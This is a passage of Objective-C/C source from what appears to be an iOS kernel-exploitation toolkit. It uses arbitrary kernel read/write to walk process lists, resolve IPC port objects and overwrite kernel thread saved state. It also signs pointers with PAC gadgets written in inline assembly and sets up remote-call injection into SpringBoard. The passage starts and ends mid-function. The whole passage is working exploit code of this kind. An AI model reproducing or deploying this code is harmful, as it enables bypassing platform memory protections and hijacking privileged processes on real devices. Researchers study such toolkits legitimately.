    /* index+5>mask used to reject buckets near the end of the table even
     * though index<=mask is the only real bound.  On a fresh boot the hash
     * can land in the last 5 buckets; reject only out-of-range indices. */
    if (!RCIsKernelPointer(table) || index > mask) {
        if (error) *error = RCError(23, @"unsafe PID hash bucket");
        return NO;
    }

    uint64_t bucketAddr = table + index * sizeof(uint64_t);
    RCLog(gRCProcFindLogger,
          @"RC DUO PROC-FIND pid_hash wanted=%d desc=0x%016llx shift=%u mask=0x%llx table=0x%016llx index=0x%llx bucket=0x%016llx",
          wanted, (unsigned long long)descriptor, shift,
          (unsigned long long)mask, (unsigned long long)table,
          (unsigned long long)index, (unsigned long long)bucketAddr);
    uint64_t rawLink = 0;
    if (!RCRead64(bucketAddr, &rawLink, error,
                  @"PID hash bucket")) return NO;
    for (unsigned chain = 0; chain < 24 && rawLink; ++chain) {
        uint64_t link = RCPointerForAccess(rawLink);
        RCLog(gRCProcFindLogger,
              @"RC DUO PROC-FIND pid_hash_chain wanted=%d chain=%u raw=0x%016llx link=0x%016llx",
              wanted, chain, (unsigned long long)rawLink,
              (unsigned long long)link);
        if (!RCIsKernelPointer(link) || link < o->proc_pid_hash_link) break;
        uint64_t proc = link - o->proc_pid_hash_link;
        uint32_t pid = UINT32_MAX;
        if (!RCRead32(proc + o->proc_pid, &pid, error, @"proc.p_pid")) {
            return NO;
        }
        if (pid == (uint32_t)wanted) {
            RCDeriveProcTaskOffset(proc);
            RCLog(gRCProcFindLogger,
                  @"RC DUO PROC-FIND pid_hash_hit wanted=%d proc=0x%016llx link=0x%016llx chain=%u",
                  wanted, (unsigned long long)proc, (unsigned long long)link,
                  chain);
            *procOut = proc;
            return YES;
        }
        if (!RCRead64(link, &rawLink, error, @"PID hash next")) return NO;
    }
    /* The runtime-verified allproc walk. */
allproc:
    {
        NSError *fallbackError = nil;
        uint64_t raw = 0;
        RCLog(gRCProcFindLogger,
              @"RC DUO PROC-FIND wanted=%d slide=0x%016llx allproc=0x%016llx",
              wanted, (unsigned long long)slide,
              (unsigned long long)(o->allproc + slide));
        if (RCRead64(o->allproc + slide, &raw, &fallbackError,
                     @"allproc head")) {
            uint64_t proc = RCPointerForAccess(raw);
            RCLog(gRCProcFindLogger,
                  @"RC DUO PROC-FIND allproc_head=0x%016llx proc=0x%016llx",
                  (unsigned long long)raw, (unsigned long long)proc);
            if (RCIsKernelPointer(proc)) {
                uint64_t nextProbe = 0, prevProbe = 0;
                uint32_t pidProbe = UINT32_MAX;
                NSError *probeError = nil;
                BOOL nextOK = RCRead64(proc + o->proc_list_next,
                                       &nextProbe, &probeError,
                                       @"allproc first le_next");
                BOOL prevOK = RCRead64(proc + o->proc_list_next + 8,
                                       &prevProbe, &probeError,
                                       @"allproc first le_prev");
                BOOL pidOK = RCRead32(proc + o->proc_pid, &pidProbe,
                                      &probeError, @"allproc first pid");
                RCLog(gRCProcFindLogger,
                      @"RC DUO PROC-FIND head_fields next_ok=%d next=0x%016llx prev_ok=%d prev=0x%016llx pid_ok=%d pid=%u proc_pid_off=0x%x",
                      nextOK, (unsigned long long)nextProbe, prevOK,
                      (unsigned long long)prevProbe, pidOK, pidProbe,
                      o->proc_pid);
                RCDeriveProcTaskOffset(proc);
            }
            for (unsigned index = 0; index < 4096 &&
                 RCIsKernelPointer(proc); ++index) {
                uint32_t pid = UINT32_MAX;
                NSError *pidError = nil;
                if (!RCRead32(proc + o->proc_pid, &pid, &pidError,
                              @"allproc proc pid")) {
                    RCLog(gRCProcFindLogger,
                          @"RC DUO PROC-FIND pid_read_failed index=%u proc=0x%016llx err=%@",
                          index, (unsigned long long)proc,
                          pidError.localizedDescription ?: @"?");
                    break;
                }
                if (index < 16) {
                    RCLog(gRCProcFindLogger,
                          @"RC DUO PROC-FIND index=%u proc=0x%016llx pid=%u",
                          index, (unsigned long long)proc, pid);
                }
                if (pid == (uint32_t)wanted) {
                    *procOut = proc;
                    if (error) *error = nil;
                    return YES;
                }
                NSError *nextError = nil;
                if (!RCRead64(proc + o->proc_list_next, &raw, &nextError,
                              @"allproc next")) {
                    RCLog(gRCProcFindLogger,
                          @"RC DUO PROC-FIND next_read_failed index=%u proc=0x%016llx err=%@",
                          index, (unsigned long long)proc,
                          nextError.localizedDescription ?: @"?");
                    break;
                }
                uint64_t next = RCPointerForAccess(raw);
                RCLog(gRCProcFindLogger,
                      @"RC DUO PROC-FIND index=%u next_raw=0x%016llx next=0x%016llx",
                      index, (unsigned long long)raw,
                      (unsigned long long)next);
                if (!raw) {
                    RCLog(gRCProcFindLogger,
                          @"RC DUO PROC-FIND next_zero index=%u", index);
                    break;
                }
                if (next == proc) {
                    RCLog(gRCProcFindLogger,
                          @"RC DUO PROC-FIND next_self index=%u", index);
                    break;
                }
                if (!RCIsKernelPointer(next)) {
                    RCLog(gRCProcFindLogger,
                          @"RC DUO PROC-FIND next_not_kernel index=%u", index);
                    break;
                }
                proc = next;
            }
        } else {
            RCLog(gRCProcFindLogger,
                  @"RC DUO PROC-FIND head_read_failed slide=0x%016llx allproc=0x%016llx err=%@",
                  (unsigned long long)slide,
                  (unsigned long long)(o->allproc + slide),
                  fallbackError.localizedDescription ?: @"?");
        }
    }

    if (error) *error = RCError(24, [NSString stringWithFormat:
        @"PID %d was absent from its kernel hash bucket", wanted]);
    return NO;
}

static BOOL RCResolveProcByName(const char *wanted, uint64_t slide,
                                uint64_t *procOut, pid_t *pidOut,
                                NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t raw = 0;
    if (!wanted || !*wanted ||
        !RCRead64(o->allproc + slide, &raw, error,
                  @"allproc.lh_first")) return NO;
    uint64_t proc = RCPointerForAccess(raw);
    for (unsigned index = 0; index < 4096 && RCIsKernelPointer(proc);
         ++index) {
        char name[17] = {0};
        uint32_t pid = 0;
        if (!RCRead(proc + o->proc_name, name, sizeof(name) - 1, error,
                    @"proc.p_comm") ||
            !RCRead32(proc + o->proc_pid, &pid, error, @"proc.p_pid")) {
            return NO;
        }
        if (strncmp(name, wanted, sizeof(name) - 1) == 0) {
            *procOut = proc;
            if (pidOut) *pidOut = (pid_t)pid;
            return YES;
        }
        if (!RCRead64(proc + o->proc_list_next, &raw, error,
                      @"proc.p_list.le_next")) return NO;
        if (!raw) break;
        uint64_t next = RCPointerForAccess(raw);
        if (next == proc) break;
        proc = next;
    }
    if (error) *error = RCError(24, [NSString stringWithFormat:
        @"process %s was absent from allproc", wanted]);
    return NO;
}

static _Atomic int32_t gRCDuoTargetPIDOverride = -1;

void RCDuoSetTargetPID(pid_t pid) {
    atomic_store(&gRCDuoTargetPIDOverride, (int32_t)pid);
}

static pid_t RCTargetPIDFromArguments(void) {
    int32_t overridePID = atomic_load(&gRCDuoTargetPIDOverride);
    if (overridePID > 1) return (pid_t)overridePID;
    NSArray<NSString *> *arguments = NSProcessInfo.processInfo.arguments;
    NSUInteger index = [arguments indexOfObject:@"--rc-target-pid"];
    if (index == NSNotFound || index + 1 >= arguments.count) return -1;
    NSInteger value = arguments[index + 1].integerValue;
    return value > 1 && value <= INT32_MAX ? (pid_t)value : -1;
}

static BOOL RCResolvePortKobject(uint64_t selfTask, mach_port_t name,
                                 uint64_t *threadOut, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t space = 0;
    if (!RCReadPointer(selfTask + o->task_itk_space, &space, error,
                       @"task.itk_space")) return NO;
    uint64_t rawTable = 0;
    if (!RCRead64(space + o->ipc_space_table, &rawTable, error,
                  @"ipc_space.is_table")) return NO;
    uint64_t table = RCDecodeSMRPointer(rawTable);
    if (!RCIsKernelPointer(table)) {
        RCLog(gRCProcFindLogger,
              @"RC DUO IPC invalid_table space=0x%016llx raw_table=0x%016llx task_itk_space=0x%x ipc_space_table=0x%x",
              (unsigned long long)space, (unsigned long long)rawTable,
              o->task_itk_space, o->ipc_space_table);
        if (error) *error = RCError(28, @"invalid decoded IPC table");
        return NO;
    }
    uint64_t entry = table + ((uint64_t)name >> 8) * o->ipc_entry_size;
    uint64_t port = 0;
    if (!RCReadPointer(entry + o->ipc_entry_object, &port, error,
                       @"ipc_entry.ie_object")) return NO;
    uint64_t rawKobject = 0;
    if (!RCRead64(port + o->ipc_port_kobject, &rawKobject, error,
                  @"ipc_port.ip_kobject")) return NO;
    uint64_t thread = RCPointerForAccess(rawKobject);
    if (!RCIsKernelPointer(thread)) {
        if (error) *error = RCError(29, @"invalid thread kobject");
        return NO;
    }
    *threadOut = thread;
    return YES;
}

static mach_port_t RCCreateExceptionPort(NSError **error) {
    mach_port_options_t options = {0};
    options.flags = MPO_INSERT_SEND_RIGHT | MPO_EXCEPTION_PORT;
    mach_port_t port = MACH_PORT_NULL;
    kern_return_t kr = mach_port_construct(mach_task_self(), &options, 0,
                                           &port);
    if (kr != KERN_SUCCESS && error) {
        *error = RCError(30, [NSString stringWithFormat:
            @"mach_port_construct failed: 0x%x", kr]);
    }
    return kr == KERN_SUCCESS ? port : MACH_PORT_NULL;
}

static void RCDestroyPort(mach_port_t port) {
    if (MACH_PORT_VALID(port)) mach_port_destroy(mach_task_self(), port);
}

static BOOL RCWaitException(mach_port_t port, RCDuoExceptionMessage *message,
                            mach_msg_timeout_t timeout, NSError **error,
                            NSString *label) {
    memset(message, 0, sizeof(*message));
    mach_msg_option_t options = MACH_RCV_MSG;
    if (timeout != MACH_MSG_TIMEOUT_NONE) options |= MACH_RCV_TIMEOUT;
    kern_return_t kr = mach_msg(&message->head,
        options, 0, sizeof(*message), port, timeout,
        MACH_PORT_NULL);
    if (kr == KERN_SUCCESS) return YES;
    if (error) *error = RCError(31, [NSString stringWithFormat:
        @"%@ exception wait failed: 0x%x", label, kr]);
    return NO;
}

static BOOL RCReplyException(RCDuoExceptionMessage *message,
                             const RCDuoThreadState *state,
                             NSError **error, NSString *label) {
    RCDuoExceptionReply reply = {0};
    reply.head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MOVE_SEND_ONCE, 0);
    reply.head.msgh_size = sizeof(reply);
    reply.head.msgh_remote_port = message->head.msgh_remote_port;
    reply.head.msgh_id = message->head.msgh_id + 100;
    reply.ndr = message->ndr;
    reply.flavor = ARM_THREAD_STATE64;
    reply.newStateCount = ARM_THREAD_STATE64_COUNT;
    reply.state = *state;
    kern_return_t kr = mach_msg(&reply.head, MACH_SEND_MSG, sizeof(reply), 0,
                                MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE,
                                MACH_PORT_NULL);
    if (kr == KERN_SUCCESS) return YES;
    if (error) *error = RCError(32, [NSString stringWithFormat:
        @"%@ exception reply failed: 0x%x", label, kr]);
    return NO;
}

static BOOL RCWaitDefaultException(mach_port_t port,
                                   RCDuoDefaultExceptionMessage *message,
                                   mach_msg_timeout_t timeout,
                                   NSError **error, NSString *label) {
    memset(message, 0, sizeof(*message));
    mach_msg_option_t options = MACH_RCV_MSG;
    if (timeout != MACH_MSG_TIMEOUT_NONE) options |= MACH_RCV_TIMEOUT;
    kern_return_t kr = mach_msg(&message->head, options, 0,
        sizeof(*message), port, timeout, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(91, [NSString stringWithFormat:
            @"%@ default exception wait failed: 0x%x", label, kr]);
        return NO;
    }
    BOOL valid = (message->head.msgh_bits & MACH_MSGH_BITS_COMPLEX) != 0 &&
        message->body.msgh_descriptor_count == 2 &&
        message->thread.type == MACH_MSG_PORT_DESCRIPTOR &&
        message->task.type == MACH_MSG_PORT_DESCRIPTOR &&
        MACH_PORT_VALID(message->thread.name) &&
        MACH_PORT_VALID(message->task.name) &&
        message->codeCount <= 2;
    if (!valid) {
        if (error) *error = RCError(92, [NSString stringWithFormat:
            @"%@ malformed default exception message id=%d size=%u descriptors=%u codes=%u",
            label, message->head.msgh_id, message->head.msgh_size,
            message->body.msgh_descriptor_count, message->codeCount]);
        return NO;
    }
    return YES;
}

static BOOL RCReplyDefaultException(RCDuoDefaultExceptionMessage *message,
                                    kern_return_t result,
                                    NSError **error, NSString *label) {
    RCDuoDefaultExceptionReply reply = {0};
    reply.head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MOVE_SEND_ONCE, 0);
    reply.head.msgh_size = sizeof(reply);
    reply.head.msgh_remote_port = message->head.msgh_remote_port;
    reply.head.msgh_id = message->head.msgh_id + 100;
    reply.ndr = message->ndr;
    reply.retCode = result;
    kern_return_t kr = mach_msg(&reply.head, MACH_SEND_MSG, sizeof(reply), 0,
                                MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE,
                                MACH_PORT_NULL);
    if (kr == KERN_SUCCESS) return YES;
    if (error) *error = RCError(93, [NSString stringWithFormat:
        @"%@ default exception reply failed: 0x%x", label, kr]);
    return NO;
}

static void RCReleaseDefaultExceptionRights(
    RCDuoDefaultExceptionMessage *message) {
    if (MACH_PORT_VALID(message->thread.name)) {
        mach_port_deallocate(mach_task_self(), message->thread.name);
        message->thread.name = MACH_PORT_NULL;
    }
    if (MACH_PORT_VALID(message->task.name)) {
        mach_port_deallocate(mach_task_self(), message->task.name);
        message->task.name = MACH_PORT_NULL;
    }
}

static BOOL RCReadSavedStateSparse(uint64_t kernelThread,
                                   uint64_t *savedStateAddress,
                                   RCDuoSavedStateHead *head,
                                   RCDuoSavedStateTail *tail,
                                   NSError **error, NSString *label) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t address = 0;
    if (!RCReadPointer(kernelThread + o->thread_machine_user_state,
                       &address, error,
                       [label stringByAppendingString:@" pointer"]) ||
        !RCRead(address, head, sizeof(*head), error,
                [label stringByAppendingString:@" head"]) ||
        !RCRead(address + offsetof(RCDuoSavedState64, x[28]),
                tail, sizeof(*tail), error,
                [label stringByAppendingString:@" tail"])) {
        return NO;
    }
    if (head->flavor != 0x15) {
        if (error) *error = RCError(94, [NSString stringWithFormat:
            @"%@ had saved-state flavor 0x%x at 0x%016llx",
            label, head->flavor, address]);
        return NO;
    }
    *savedStateAddress = address;
    return YES;
}

static BOOL RCSparseSavedStateMatchesThreadState(
    const RCDuoSavedStateHead *head,
    const RCDuoSavedStateTail *tail,
    const RCDuoThreadState *threadState) {
    /* machine_thread_get_state exports authenticated pointer fields, while
     * the in-kernel ARM_SAVED_STATE64 keeps their canonical user VAs. */
    return head->x0 == threadState->x[0] &&
        tail->x28 == threadState->x[28] &&
        tail->fp == (threadState->fp & kDuoUserVAMask) &&
        tail->lr == (threadState->lr & kDuoUserVAMask) &&
        tail->sp == (threadState->sp & kDuoUserVAMask) &&
        tail->pc == (threadState->pc & kDuoUserVAMask) &&
        tail->cpsr == threadState->cpsr;
}

static BOOL RCWriteSavedStateWord(uint64_t address, uint64_t value,
                                  NSError **error, NSString *label) {
    BOOL wrote = NO;
    if (gRCDuoWorkerIO) {
        NSError *workerError = nil;
        wrote = RCDuoWorkerIOWrite(gRCDuoWorkerIO, address,
                                   &value, sizeof(value),
                                   &workerError);
        if (!wrote && error) *error = RCError(95,
            [NSString stringWithFormat:
                @"%@ worker write at 0x%016llx failed: %@",
                label, address,
                workerError.localizedDescription ?: @"unknown"]);
    } else {
        int status = krw_kwritebuf(address, &value, sizeof(value));
        wrote = status == KRWStatusOK;
        if (!wrote && error) *error = RCError(status,
            [NSString stringWithFormat:
                @"%@ write at 0x%016llx failed: %@",
                label, address,
                krw_last_error().length ? krw_last_error() : @"unknown"]);
    }
    if (!wrote) return NO;
    uint64_t readback = 0;
    if (!RCRead(address, &readback, sizeof(readback), error,
                [label stringByAppendingString:@" readback"])) return NO;
    if (readback != value) {
        if (error) *error = RCError(96, [NSString stringWithFormat:
            @"%@ readback mismatch expected=0x%016llx got=0x%016llx",
            label, value, readback]);
        return NO;
    }
    return YES;
}

static BOOL RCExceptionIsInjectedGuard(const RCDuoExceptionMessage *message,
                                       uint64_t guardCode) {
    if (!message || message->exception != EXC_GUARD ||
        message->codeCount < 1) return NO;
    uint64_t observed = message->code[0];
    return observed == guardCode ||
        ((observed >> 61) == GUARD_TYPE_MACH_PORT &&
         (observed & UINT64_C(0xffffffff)) == UINT64_C(0xf503));
}

__attribute__((naked, noinline))
static void RCDuoPACPairGadget(void) {
    __asm__ volatile(
        ".long 0xdac10230\n" /* pacia x16, x17 */
        ".long 0xdac102b4\n" /* pacia x20, x21 */
        "str x16, [x22]\n"
        "str x20, [x22, #8]\n"
        ".long 0xaa1003e0\n" /* mov x0, x16 */
        "ret\n");
}

__attribute__((naked, noinline))
static void RCDuoPACReturnTrap(void) {
    __asm__ volatile(
        "mov x9, #0x401\n"
        "ldr x9, [x9]\n"
        "brk #0\n");
}

static uint64_t RCLocalPACIA(uint64_t value, uint64_t modifier) {
    uint64_t result = value & kDuoUserVAMask;
    __asm__ volatile(
        "mov x16, %[value]\n"
        "mov x17, %[modifier]\n"
        ".long 0xdac10230\n"
        "mov %[value], x16\n"
        : [value] "+r"(result)
        : [modifier] "r"(modifier)
        : "x16", "x17");
    return result;
}

static BOOL RCDyldSlideForAddress(const void *address, intptr_t *slideOut) {
    if (!address || !slideOut) return NO;
    Dl_info info = {0};
    if (dladdr(address, &info) == 0 || !info.dli_fbase) return NO;
    uint32_t imageCount = _dyld_image_count();
    for (uint32_t index = 0; index < imageCount; ++index) {
        if ((const void *)_dyld_get_image_header(index) == info.dli_fbase) {
            *slideOut = _dyld_get_image_vmaddr_slide(index);
            return YES;
        }
    }
    return NO;
}

static BOOL RCReadProcessIdentity(pid_t pid, RCDuoProcBSDInfo *identity,
                                  int *queryError) {
    if (!identity) return NO;
    memset(identity, 0, sizeof(*identity));
    errno = 0;
    int copied = proc_pidinfo(pid, RCProcPIDTBSDInfo, 0, identity,
                              (int)sizeof(*identity));
    if (queryError) *queryError = errno;
    return copied == (int)sizeof(*identity) && identity->pid == (uint32_t)pid;
}

static NSString *RCProcessIdentityName(const RCDuoProcBSDInfo *identity) {
    if (!identity) return @"";
    char name[sizeof(identity->name) + 1] = {0};
    memcpy(name, identity->name, sizeof(identity->name));
    if (!name[0]) {
        memcpy(name, identity->command, sizeof(identity->command));
    }
    return [NSString stringWithUTF8String:name] ?: @"";
}

static BOOL RCProcessIdentityIsLiveSpringBoard(
    const RCDuoProcBSDInfo *identity,
    const RCDuoProcBSDInfo *expected) {
    if (!identity || identity->status == SZOMB ||
        (identity->flags & RCProcFlagInExit) != 0 ||
        ![RCProcessIdentityName(identity) isEqualToString:@"SpringBoard"]) {
        return NO;
    }
    return !expected ||
        (identity->pid == expected->pid &&
         identity->startSeconds == expected->startSeconds &&
         identity->startMicroseconds == expected->startMicroseconds);
}

static BOOL RCVerifyLiveSpringBoardIdentity(
    pid_t pid, const RCDuoProcBSDInfo *expected,
    NSError **error, NSString *label) {
    RCDuoProcBSDInfo current = {0};
    int queryError = 0;
    if (RCReadProcessIdentity(pid, &current, &queryError)) {
        if (RCProcessIdentityIsLiveSpringBoard(&current, expected))
            return YES;
        if (error) *error = RCError(210, [NSString stringWithFormat:
            @"%@ process identity changed for pid %d",
            label, pid]);
        return NO;
    }
    /* A sandboxed app may be denied PROC_PIDTBSDINFO for SpringBoard.
     * kill(pid, 0) still distinguishes the original live PID (EPERM) from
     * a PID that exited (ESRCH), without touching a potentially stale kernel
     * allocation.  PID reuse cannot occur during this bounded call window. */
    errno = 0;
    int existence = kill(pid, 0);
    int existenceError = errno;
    if (existence == 0 || existenceError == EPERM) return YES;
    if (error) *error = RCError(210, [NSString stringWithFormat:
        @"%@ process identity changed for pid %d (proc_pidinfo=%d kill=%d)",
        label, pid, queryError, existenceError]);
    return NO;
}

static void RCLogAddressMetadata(krw_log_block_t logger, NSString *label,
                                 const void *address) {
    Dl_info info = {0};
    intptr_t slide = 0;
    BOOL described = address && dladdr(address, &info) != 0;
    BOOL hasSlide = described && RCDyldSlideForAddress(address, &slide);
    uint64_t value = (uint64_t)(uintptr_t)address & kDuoUserVAMask;
    uint64_t base = (uint64_t)(uintptr_t)info.dli_fbase & kDuoUserVAMask;
    RCLog(logger,
        @"RC DUO SIGNAL_ADDRESS %@=0x%016llx image=%s base=0x%016llx image_offset=0x%llx symbol=%s symbol_offset=0x%llx slide=%@0x%llx",
        label, value, described && info.dli_fname ? info.dli_fname : "none",
        base, described && value >= base ? value - base : 0,
        described && info.dli_sname ? info.dli_sname : "none",
        described && info.dli_saddr &&
            value >= ((uint64_t)(uintptr_t)info.dli_saddr & kDuoUserVAMask) ?
            value - ((uint64_t)(uintptr_t)info.dli_saddr & kDuoUserVAMask) : 0,
        hasSlide ? @"" : @"unresolved/", (uint64_t)slide);
}

static _Atomic unsigned gRCDuoSignalProbeCount;
static _Atomic unsigned gRCDuoSignalInjectionCount;

typedef struct {
    _Atomic int phase;
    _Atomic mach_port_t threadPort;
    BOOL blockSignal;
} RCDuoSignalInjectionContext;

static void RCDuoSignalProbeHandler(int signalNumber) {
    (void)signalNumber;
    atomic_fetch_add_explicit(&gRCDuoSignalProbeCount, 1,
                              memory_order_relaxed);
}

static void RCDuoSignalInjectionHandler(int signalNumber) {
    (void)signalNumber;
    atomic_fetch_add_explicit(&gRCDuoSignalInjectionCount, 1,
                              memory_order_relaxed);
}

static void *RCDuoSignalInjectionThread(void *rawContext) {
    RCDuoSignalInjectionContext *context = rawContext;
    sigset_t set;
    sigemptyset(&set);
    sigaddset(&set, SIGUSR1);
    (void)pthread_sigmask(context->blockSignal ? SIG_BLOCK : SIG_UNBLOCK,
                          &set, NULL);
    atomic_store_explicit(&context->threadPort, mach_thread_self(),
                          memory_order_release);
    atomic_store_explicit(&context->phase, 1, memory_order_release);
    while (atomic_load_explicit(&context->phase,
                                memory_order_acquire) == 1) {
        __asm__ volatile("yield");
    }
    return NULL;
}

static BOOL RCWaitSignalInjectionThread(RCDuoSignalInjectionContext *context,
                                        NSError **error,
                                        NSString *label) {
    for (unsigned tick = 0; tick < 200; ++tick) {
        if (atomic_load_explicit(&context->phase,
                                 memory_order_acquire) == 1 &&
            MACH_PORT_VALID(atomic_load_explicit(&context->threadPort,
                                                  memory_order_acquire))) {
            return YES;
        }
        usleep(10000);
    }
    if (error) *error = RCError(128, [NSString stringWithFormat:
        @"%@ did not publish its thread port", label]);
    return NO;
}

static BOOL RCReadSignalProbeSnapshot(uint64_t proc, void *snapshot,
                                      size_t size, NSError **error,
                                      NSString *label) {
    uint8_t *bytes = snapshot;
    for (size_t offset = 0; offset < size; offset += 16) {
        size_t chunk = MIN((size_t)16, size - offset);
        if (!RCRead(proc + offset, bytes + offset, chunk, error,
                    [NSString stringWithFormat:@"%@ +0x%zx", label,
                                               offset])) return NO;
    }
    return YES;
}

BOOL krw_duo_signal_layout_probe(krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(122,
            @"signal layout probe requires exact Duo KRW");
        return NO;
    }

    enum {
        RCSignalProbeDumpSize = 0x600,
        RCSignalProbeFirstOffset = 0x80,
        RCSignalProbeLastOffset = 0x300,
    };
    const int firstSignal = SIGUSR1;
    const int secondSignal = SIGUSR2;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    uint8_t before[RCSignalProbeDumpSize] = {0};
    uint8_t installed[RCSignalProbeDumpSize] = {0};
    uint8_t restored[RCSignalProbeDumpSize] = {0};
    uint8_t target[RCSignalProbeDumpSize] = {0};
    uint64_t selfProc = 0, targetProc = 0;
    uint32_t sigactsOffset = UINT32_MAX;
    struct sigaction oldFirst = {0}, oldSecond = {0};
    BOOL firstInstalled = NO, secondInstalled = NO;
    BOOL sessionOpen = NO, passed = NO;

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus, [NSString stringWithFormat:
            @"signal layout bulk session failed: %@",
            krw_last_error().length ? krw_last_error() : @"unknown"]);
        goto cleanup;
    }
    sessionOpen = YES;

    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        operationError = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError) ||
        !RCReadSignalProbeSnapshot(selfProc, before, sizeof(before),
                                   &operationError,
                                   @"signal layout self snapshot")) {
        goto cleanup;
    }
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"signal layout target name") ||
        strcmp(targetName, "SpringBoard") != 0) {
        if (!operationError) operationError = RCError(40,
            @"signal layout target was not SpringBoard");
        goto cleanup;
    }

    struct sigaction action = {0};
    action.sa_handler = RCDuoSignalProbeHandler;
    sigemptyset(&action.sa_mask);
    if (sigaction(firstSignal, &action, &oldFirst) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"temporary SIGUSR1 action failed: %s", strerror(errno)]);
        goto cleanup;
    }
    firstInstalled = YES;
    if (sigaction(secondSignal, &action, &oldSecond) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"temporary SIGUSR2 action failed: %s", strerror(errno)]);
        goto cleanup;
    }
    secondInstalled = YES;
    if (!RCReadSignalProbeSnapshot(selfProc, installed, sizeof(installed),
                                   &operationError,
                                   @"signal layout installed snapshot")) {
        goto cleanup;
    }

    if (sigaction(secondSignal, &oldSecond, NULL) != 0 ||
        sigaction(firstSignal, &oldFirst, NULL) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"temporary signal-action restore failed: %s", strerror(errno)]);
        goto cleanup;
    }
    secondInstalled = NO;
    firstInstalled = NO;
    if (!RCReadSignalProbeSnapshot(selfProc, restored, sizeof(restored),
                                   &operationError,
                                   @"signal layout restored snapshot") ||
        !RCReadSignalProbeSnapshot(targetProc, target, sizeof(target),
                                   &operationError,
                                   @"signal layout target snapshot")) {
        goto cleanup;
    }

    for (uint32_t offset = RCSignalProbeFirstOffset;
         offset <= RCSignalProbeLastOffset; offset += 8) {
        uint32_t firstAction = offset + firstSignal * sizeof(uint64_t);
        uint32_t secondAction = offset + secondSignal * sizeof(uint64_t);
        uint32_t firstTramp = firstAction + 32 * sizeof(uint64_t);
        uint32_t secondTramp = secondAction + 32 * sizeof(uint64_t);
        if (secondTramp + sizeof(uint64_t) > sizeof(installed)) break;
        uint64_t beforeFirst = 0, beforeSecond = 0;
        uint64_t beforeFirstTramp = 0, beforeSecondTramp = 0;
        uint64_t afterFirst = 0, afterSecond = 0;
        uint64_t afterFirstTramp = 0, afterSecondTramp = 0;
        uint64_t restoredFirst = 0, restoredSecond = 0;
        uint64_t restoredFirstTramp = 0, restoredSecondTramp = 0;
        memcpy(&beforeFirst, before + firstAction, sizeof(beforeFirst));
        memcpy(&beforeSecond, before + secondAction, sizeof(beforeSecond));
        memcpy(&afterFirst, installed + firstAction, sizeof(afterFirst));
        memcpy(&afterSecond, installed + secondAction, sizeof(afterSecond));
        memcpy(&afterFirstTramp, installed + firstTramp,
               sizeof(afterFirstTramp));
        memcpy(&afterSecondTramp, installed + secondTramp,
               sizeof(afterSecondTramp));
        memcpy(&beforeFirstTramp, before + firstTramp,
               sizeof(beforeFirstTramp));
        memcpy(&beforeSecondTramp, before + secondTramp,
               sizeof(beforeSecondTramp));
        memcpy(&restoredFirst, restored + firstAction,
               sizeof(restoredFirst));
        memcpy(&restoredSecond, restored + secondAction,
               sizeof(restoredSecond));
        memcpy(&restoredFirstTramp, restored + firstTramp,
               sizeof(restoredFirstTramp));
        memcpy(&restoredSecondTramp, restored + secondTramp,
               sizeof(restoredSecondTramp));
        if (afterFirst == 0 || afterFirstTramp == 0 ||
            afterFirst != afterSecond ||
            afterFirstTramp != afterSecondTramp ||
            afterFirst == beforeFirst || afterSecond == beforeSecond ||
            restoredFirst != beforeFirst || restoredSecond != beforeSecond) {
            continue;
        }
        RCLog(logger,
            @"RC DUO SIGNAL_LAYOUT candidate=0x%x handler=0x%016llx trampoline=0x%016llx restored_trampoline=0x%016llx/0x%016llx previous_trampoline=0x%016llx/0x%016llx",
            offset, afterFirst, afterFirstTramp, restoredFirstTramp,
            restoredSecondTramp, beforeFirstTramp, beforeSecondTramp);
        if (sigactsOffset != UINT32_MAX) {
            operationError = RCError(123,
                @"signal layout discovery was ambiguous");
            goto cleanup;
        }
        sigactsOffset = offset;
    }
    if (sigactsOffset == UINT32_MAX) {
        unsigned changes = 0;
        for (uint32_t offset = 0; offset + 8 <= sizeof(installed) &&
             changes < 24; offset += 8) {
            uint64_t beforeValue = 0, installedValue = 0, restoredValue = 0;
            memcpy(&beforeValue, before + offset, sizeof(beforeValue));
            memcpy(&installedValue, installed + offset,
                   sizeof(installedValue));
            memcpy(&restoredValue, restored + offset,
                   sizeof(restoredValue));
            if (beforeValue == installedValue) continue;
            RCLog(logger,
                @"RC DUO SIGNAL_LAYOUT diff=0x%x before=0x%016llx installed=0x%016llx restored=0x%016llx",
                offset, beforeValue, installedValue, restoredValue);
            ++changes;
        }
        operationError = RCError(124,
            @"signal layout discovery found no exact restored action pair");
        goto cleanup;
    }

    uint32_t firstActionOffset = sigactsOffset +
        firstSignal * sizeof(uint64_t);
    uint32_t firstTrampOffset = firstActionOffset +
        32 * sizeof(uint64_t);
    uint64_t storedHandler = 0, storedTrampoline = 0;
    memcpy(&storedHandler, installed + firstActionOffset,
           sizeof(storedHandler));
    memcpy(&storedTrampoline, installed + firstTrampOffset,
           sizeof(storedTrampoline));
    uint64_t canonicalHandler =
